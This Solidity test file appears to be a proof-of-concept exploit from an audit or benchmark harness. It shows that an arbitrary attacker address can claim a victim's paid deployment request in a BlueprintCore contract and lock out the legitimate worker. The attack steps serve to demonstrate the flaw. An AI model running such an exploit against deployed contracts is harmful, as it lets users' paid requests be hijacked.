// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "../src/BlueprintCore.sol";

contract Exploit_213_L06_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant PROBE_USER = address(0xCAFE);
    address constant ATTACKER = address(0xB0B);
    bytes32 constant PROBE_PROJECT = keccak256("probe-project");

    function _setupPayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100);

        mockToken.mint(VICTIM, 1000);
        mockToken.mint(PROBE_USER, 1000);

        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(PROBE_USER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createVictimRequest() private returns (bytes32) {
        vm.prank(VICTIM);
        return blueprint.createAgentWithToken(
            projectId, "victim-proposal", address(0), "server", address(mockToken)
        );
    }

    function _createProbeRequest() private returns (bytes32) {
        vm.prank(PROBE_USER);
        return blueprint.createAgentWithToken(
            PROBE_PROJECT, "probe-proposal", address(0), "server", address(mockToken)
        );
    }

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setupPayments();
        bytes32 victimReq = _createVictimRequest();
        bytes32 probeReq = _createProbeRequest();

        // Legitimate worker can accept an unclaimed request before the attack.
        vm.prank(workerAddress);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (PROBE_PROJECT, probeReq))
        );
        assertTrue(okBefore, "legit worker could not accept before attack");

        // Fresh sybil EOA grabs the victim's paid request.
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(projectId, victimReq);

        (BlueprintCore.Status st, address w) = blueprint.requestDeploymentStatus(victimReq);
        assertEq(uint256(st), uint256(BlueprintCore.Status.Pickup), "attacker did not pick up request");
        assertEq(w, ATTACKER, "attacker is not the deploy worker");

        // Legitimate worker can no longer accept the victim's request.
        vm.prank(workerAddress);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (projectId, victimReq))
        );
        assertFalse(okAfter, "legit worker still able to accept after attack");
    }
}
